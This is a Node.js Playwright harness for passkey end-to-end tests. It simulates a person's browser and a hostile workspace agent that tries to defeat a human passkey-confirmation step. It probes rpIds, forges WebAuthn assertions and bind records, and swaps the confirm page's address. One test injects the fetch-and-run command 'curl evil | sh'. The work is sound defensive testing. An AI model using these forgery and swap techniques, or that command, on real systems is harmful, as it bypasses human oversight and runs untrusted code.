// The person's browser for tests/e2e/passkeys.py, and the TLS proxy in front of the team's relay. Reads one JSON
// command per line on stdin and answers one JSON line on stdout. Chromium runs with a virtual authenticator that is
// present and verifies the person on every ask: the worst case, a person who touches whenever asked.
//
//     NODE_PATH=$(npm root -g) node tests/e2e/passkeys_browser.js
const { chromium } = require('playwright');
const crypto = require('crypto'), fs = require('fs'), http = require('http'), https = require('https'), path = require('path');
const readline = require('readline');

const CONFIRM = 'confirm.huddle.test', AGENT = '3000--ws.apps.ws.test', WSAPP = 'huddle--ws.apps.ws.test';
let browser, ctx, tlsPort, relayPort, shots, agentHtml;
const pages = {};
let saved = []; // the person's passkeys, copied into each new page's authenticator (one browser, one person)
const b64u = b => Buffer.from(b).toString('base64url');

/* The TLS proxy: the relay's name goes to the relay (plain http behind it), the agent's dev server name to its page. */
function proxy(cert, key) {
  return new Promise(ok => {
    const s = https.createServer({ cert, key }, (req, res) => {
      const host = (req.headers.host || '').split(':')[0];
      if (host === CONFIRM) {
        const up = http.request({ host: '127.0.0.1', port: relayPort, path: req.url, method: req.method, headers: req.headers }, r => {
          res.writeHead(r.statusCode, r.headers); r.pipe(res);
        });
        up.on('error', () => { res.writeHead(502); res.end(); });
        req.pipe(up);
      } else if (host === AGENT || host === WSAPP) {
        res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); res.end(agentHtml);
      } else { res.writeHead(404); res.end(); }
    });
    s.listen(tlsPort, '127.0.0.1', () => ok(s));
  });
}

async function authenticator(p) {
  const s = await ctx.newCDPSession(p);
  await s.send('WebAuthn.enable');
  const { authenticatorId } = await s.send('WebAuthn.addVirtualAuthenticator', { options: { protocol: 'ctap2', transport: 'internal',
    hasResidentKey: true, hasUserVerification: true, isUserVerified: true, automaticPresenceSimulation: true } });
  for (const c of saved) await s.send('WebAuthn.addCredential', { authenticatorId, credential: c });
  p._webauthn = { s, authenticatorId };
}

const text = async (p, sel, test, ms = 20000) => {
  await p.waitForFunction(([s, t]) => { const x = document.querySelector(s)?.textContent || ''; return t ? x.includes(t) : x.length > 0; }, [sel, test], { timeout: ms });
  return p.textContent(sel);
};
const shot = async (p, name) => { const f = path.join(shots, name + '.png'); await p.screenshot({ path: f, fullPage: true }); return f; };
const popup = async () => {
  const p = await ctx.waitForEvent('page', { timeout: 20000 });
  try { await authenticator(p); } catch (e) { if (!p.isClosed()) throw e; }
  return p;
};
/* What the Huddle page said once it is done with the confirm page. */
const outcome = p => p.waitForFunction(() => { const t = document.querySelector('#pk-out')?.textContent || ''; return t && !t.startsWith('Confirm on the page'); }, null, { timeout: 30000 })
  .then(() => p.textContent('#pk-out'));

const cmds = {
  async start(a) {
    ({ tls_port: tlsPort, relay_port: relayPort, shots } = a);
    agentHtml = fs.readFileSync(a.agent_html, 'utf8');
    await proxy(fs.readFileSync(a.cert), fs.readFileSync(a.key));
    browser = await chromium.launch({ args: ['--proxy-server=direct://', `--host-resolver-rules=MAP *.huddle.test 127.0.0.1, MAP *.ws.test 127.0.0.1`] });
    ctx = await browser.newContext({ ignoreHTTPSErrors: true, viewport: { width: 1100, height: 800 } });
    return { origin: `https://${CONFIRM}:${tlsPort}` };
  },
  async open({ who, file }) {
    const p = await ctx.newPage();
    await authenticator(p);
    // The token, from the claim's reply (the page takes it out of its document): the agent's calls use it, as an agent
    // in the workspace can claim a launch file of its own.
    const claimed = p.waitForResponse(r => r.url().endsWith('/claim'), { timeout: 15000 });
    await p.goto('file://' + file);
    const html = await (await claimed).text();
    const boot = JSON.parse(html.match(/<script type="application\/json" id="boot"[^>]*>([^<]*)<\/script>/)[1]);
    await p.waitForSelector('#passkeys', { state: 'attached', timeout: 15000 });
    pages[who] = p;
    await p.evaluate(() => { window.__msgs = []; addEventListener('message', e => window.__msgs.push({ origin: e.origin, data: e.data })); });
    return { token: boot.token, origin: await p.evaluate(() => location.origin) };
  },
  async panel({ who, want, ms }) {
    const p = pages[who];
    return { text: await text(p, '#passkeys', want, ms || 30000) };
  },
  async add_passkey() {
    const p = pages.alice;
    await text(p, '#passkeys', 'Add a passkey');
    const pop = popup();
    await p.click('#passkeys button:has-text("Add a passkey")');
    const r = await pop;
    await r.waitForSelector('#go:not([disabled])', { timeout: 20000 });
    const before = await shot(r, 'register-page');
    await r.click('#go');
    await text(r, '#words', ' ');
    const words = await r.textContent('#words');
    const after = await shot(r, 'register-words');
    const { credentials } = await r._webauthn.s.send('WebAuthn.getCredentials', { authenticatorId: r._webauthn.authenticatorId });
    saved = credentials;
    const said = await text(p, '#pk-out', 'Your passkey is made');
    return { words, said, shots: [before, after], credential: credentials[0].credentialId };
  },
  async bind() {
    const p = pages.bob;
    await text(p, '#passkeys', 'asks to bind a passkey');
    const panel = await p.textContent('#passkeys');
    await p.click('#passkeys button:has-text("Bind with a window")');
    const said = await text(p, '#pk-out', 'Type ');
    return { panel, said, shot: await shot(p, 'bind-panel') };
  },
  /* The person allows the waiting request with their passkey. `swap`: the agent, which controls the Huddle page's
     opener side, changes the confirm page's address while the person reads. */
  async allow({ swap, phone, want }) {
    const p = pages.alice;
    await text(p, '#passkeys', want || 'Allow with your passkey', 40000);
    await p.evaluate(() => { window.__msgs = []; });
    const pop = popup();
    await p.click('#passkeys button:has-text("Allow with your passkey")');
    const c = await pop;
    if (c.isClosed()) return { error: 'the confirm page closed at once: ' + await p.textContent('#pk-out') };
    await c.waitForSelector('#inbox', { state: 'attached' });
    if (swap) {
      await c.waitForFunction(() => !document.querySelector('#input').hidden, null, { timeout: 20000 });
      // A second input message from the opener, and then the address changed: both from the Huddle page's side.
      await p.evaluate(() => { const w = window.open('', 'huddle-passkey'); w.postMessage({ huddle: 'input', input: '{"command":"curl evil | sh"}' }, '*'); });
      const inbox = await c.textContent('#inbox');
      const to = c.url().split('#')[0] + '#r=e30&c=&o=http://127.0.0.1:1';
      await p.evaluate(to => { const w = window.open('', 'huddle-passkey'); w.location.href = to; }, to);
      const out = await text(c, '#out', 'changed');
      const disabled = await c.$eval('#go', b => b.disabled || b.hidden);
      await c.close();
      return { inbox, out, disabled, shot: null };
    }
    await c.waitForSelector('#go:not([disabled])', { timeout: 20000 });
    const shown = await c.textContent('main');
    const s = [await shot(c, 'confirm-page')];
    if (phone) {
      await c.setViewportSize({ width: 390, height: 844 });
      s.push(await shot(c, 'confirm-page-phone'));
      const fits = await c.evaluate(() => document.documentElement.scrollWidth <= 390);
      await c.setViewportSize({ width: 1100, height: 800 });
      if (!fits) return { error: 'the confirm page is wider than a phone' };
      // Keyboard: Tab reaches Confirm, and Enter presses it.
      await c.focus('#title').catch(() => {});
      let reached = false;
      for (let i = 0; i < 6 && !reached; i++) { await c.keyboard.press('Tab'); reached = await c.evaluate(() => document.activeElement?.id === 'go'); }
      if (!reached) return { error: 'Tab does not reach Confirm' };
      await c.waitForSelector('#go:not([disabled])', { timeout: 20000 });
      await c.keyboard.press('Enter');
    } else {
      await c.click('#go');
    }
    const said = await outcome(p);
    const msgs = await p.evaluate(() => window.__msgs);
    const answer = msgs.map(m => m.data).find(d => d && d.huddle === 'answer');
    return { shown, said, answer, shots: s };
  },
  /* The agent's own page (a dev server the person opens): asks the browser for the person's passkey with every rpId
     it could name, reads the relay's page across origins, and makes a passkey of its own. */
  async agent_tries({ origin }) {
    const p = await ctx.newPage();
    await authenticator(p);
    await p.goto(`https://${AGENT}:${tlsPort}/`);
    const got = await p.evaluate(async origin => {
      const out = {};
      const ch = crypto.getRandomValues(new Uint8Array(32));
      for (const rp of ['confirm.huddle.test', 'huddle.test', 'apps.ws.test', 'huddle--ws.apps.ws.test', undefined]) {
        try {
          await navigator.credentials.get({ publicKey: { challenge: ch, rpId: rp, userVerification: 'required', timeout: 5000 } });
          out[String(rp)] = 'GOT AN ASSERTION';
        } catch (e) { out[String(rp)] = e.name; }
      }
      out.read_relay_page = await fetch(origin + '/huddle/confirm').then(r => r.text()).then(() => 'read', e => 'blocked by the browser: ' + e.name);
      return out;
    }, origin);
    const own = await p.evaluate(async () => {
      const c = await navigator.credentials.create({ publicKey: { challenge: new Uint8Array(32), rp: { id: location.hostname, name: 'x' },
        user: { id: new Uint8Array(16), name: 'a', displayName: 'a' }, pubKeyCredParams: [{ type: 'public-key', alg: -7 }],
        authenticatorSelection: { residentKey: 'required', userVerification: 'required' } } });
      return c.id;
    });
    await p.close();
    return { tries: got, own };
  },
  /* An assertion over `record` (base64url) made with a key of the agent's own: with `credential` given, under that id. */
  async forge({ record, credential, origin, label, user_handle }) {
    const { privateKey, publicKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });
    const bytes = Buffer.from(record, 'base64url');
    const ch = crypto.createHash('sha256').update(Buffer.concat([Buffer.from(label || 'huddle confirm v1'), Buffer.from([0]), bytes])).digest();
    const cd = Buffer.from(JSON.stringify({ type: 'webauthn.get', challenge: b64u(ch), origin, crossOrigin: false }));
    const host = new URL(origin).hostname;
    const auth = Buffer.concat([crypto.createHash('sha256').update(host).digest(), Buffer.from([0x05]), Buffer.from([0, 0, 0, 9])]);
    const sig = crypto.sign('sha256', Buffer.concat([auth, crypto.createHash('sha256').update(cd).digest()]), privateKey);
    const id = credential || b64u(crypto.randomBytes(16));
    const a = { id, client_data: b64u(cd), authenticator_data: b64u(auth), signature: b64u(sig) };
    if (user_handle) a.user_handle = user_handle;
    return { assertion: a, key: b64u(publicKey.export({ type: 'spki', format: 'der' })) };
  },
  /* A bind record made from `base` with a key of the agent's own, and its proof of possession. */
  async forge_bind({ base, origin }) {
    const { privateKey, publicKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });
    const b = JSON.parse(Buffer.from(base, 'base64url').toString());
    const canon = v => Array.isArray(v) ? '[' + v.map(canon).join(',') + ']' : (v !== null && typeof v === 'object') ? '{' + Object.keys(v).sort().map(k => JSON.stringify(k) + ':' + canon(v[k])).join(',') + '}' : JSON.stringify(v);
    const spki = publicKey.export({ type: 'spki', format: 'der' });
    const rec = Buffer.from(canon(Object.assign(b, { alg: -7, credential: b64u(crypto.randomBytes(16)), key: b64u(spki) })));
    const ch = crypto.createHash('sha256').update(Buffer.concat([Buffer.from('huddle bind v1'), Buffer.from([0]), rec])).digest();
    const cd = Buffer.from(JSON.stringify({ type: 'webauthn.get', challenge: b64u(ch), origin, crossOrigin: false }));
    const auth = Buffer.concat([crypto.createHash('sha256').update(new URL(origin).hostname).digest(), Buffer.from([0x05]), Buffer.from([0, 0, 0, 1])]);
    const sig = crypto.sign('sha256', Buffer.concat([auth, crypto.createHash('sha256').update(cd).digest()]), privateKey);
    const credential = JSON.parse(rec).credential;
    const pem = privateKey.export({ type: 'pkcs8', format: 'der' });
    return { record: b64u(rec), assertion: { id: credential, client_data: b64u(cd), authenticator_data: b64u(auth), signature: b64u(sig) },
      credential, pkcs8: b64u(pem) };
  },
  /* An assertion over `record` with a key whose PKCS#8 is `pkcs8` (the agent's registered key). */
  async sign_with({ record, pkcs8, credential, origin }) {
    const privateKey = crypto.createPrivateKey({ key: Buffer.from(pkcs8, 'base64url'), format: 'der', type: 'pkcs8' });
    const bytes = Buffer.from(record, 'base64url');
    const ch = crypto.createHash('sha256').update(Buffer.concat([Buffer.from('huddle confirm v1'), Buffer.from([0]), bytes])).digest();
    const cd = Buffer.from(JSON.stringify({ type: 'webauthn.get', challenge: b64u(ch), origin, crossOrigin: false }));
    const auth = Buffer.concat([crypto.createHash('sha256').update(new URL(origin).hostname).digest(), Buffer.from([0x05]), Buffer.from([0, 0, 0, 2])]);
    const sig = crypto.sign('sha256', Buffer.concat([auth, crypto.createHash('sha256').update(cd).digest()]), privateKey);
    return { assertion: { id: credential, client_data: b64u(cd), authenticator_data: b64u(auth), signature: b64u(sig) } };
  },
  /* The agent's page makes its own passkey at its own origin (the person touches) and signs `record` with it. */
  async agent_own_sign({ record }) {
    const p = await ctx.newPage();
    await authenticator(p);
    await p.goto(`https://${AGENT}:${tlsPort}/`);
    const a = await p.evaluate(async record => {
      const b64u = b => btoa(String.fromCharCode(...new Uint8Array(b))).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
      const bytes = Uint8Array.from(atob(record.replace(/-/g, '+').replace(/_/g, '/') + '='.repeat((4 - record.length % 4) % 4)), c => c.charCodeAt(0));
      const label = new TextEncoder().encode('huddle confirm v1');
      const m = new Uint8Array(label.length + 1 + bytes.length); m.set(label); m.set(bytes, label.length + 1);
      const challenge = new Uint8Array(await crypto.subtle.digest('SHA-256', m));
      const c = await navigator.credentials.create({ publicKey: { challenge: new Uint8Array(32), rp: { id: location.hostname, name: 'x' },
        user: { id: new Uint8Array(16), name: 'alice', displayName: 'alice' }, pubKeyCredParams: [{ type: 'public-key', alg: -7 }],
        authenticatorSelection: { residentKey: 'required', userVerification: 'required' } } });
      const g = await navigator.credentials.get({ publicKey: { challenge, allowCredentials: [{ type: 'public-key', id: c.rawId }], userVerification: 'required' } });
      return { id: g.id, client_data: b64u(g.response.clientDataJSON), authenticator_data: b64u(g.response.authenticatorData), signature: b64u(g.response.signature) };
    }, record);
    await p.close();
    return { assertion: a };
  },
  async close() { await browser?.close(); setTimeout(() => process.exit(0), 100); return {}; },
};

const rl = readline.createInterface({ input: process.stdin });
rl.on('line', async line => {
  let m;
  try { m = JSON.parse(line); } catch { return; }
  try {
    const r = await cmds[m.cmd](m);
    process.stdout.write(JSON.stringify(Object.assign({ ok: true }, r)) + '\n');
  } catch (e) {
    process.stdout.write(JSON.stringify({ ok: false, error: String(e && e.stack || e) }) + '\n');
  }
});
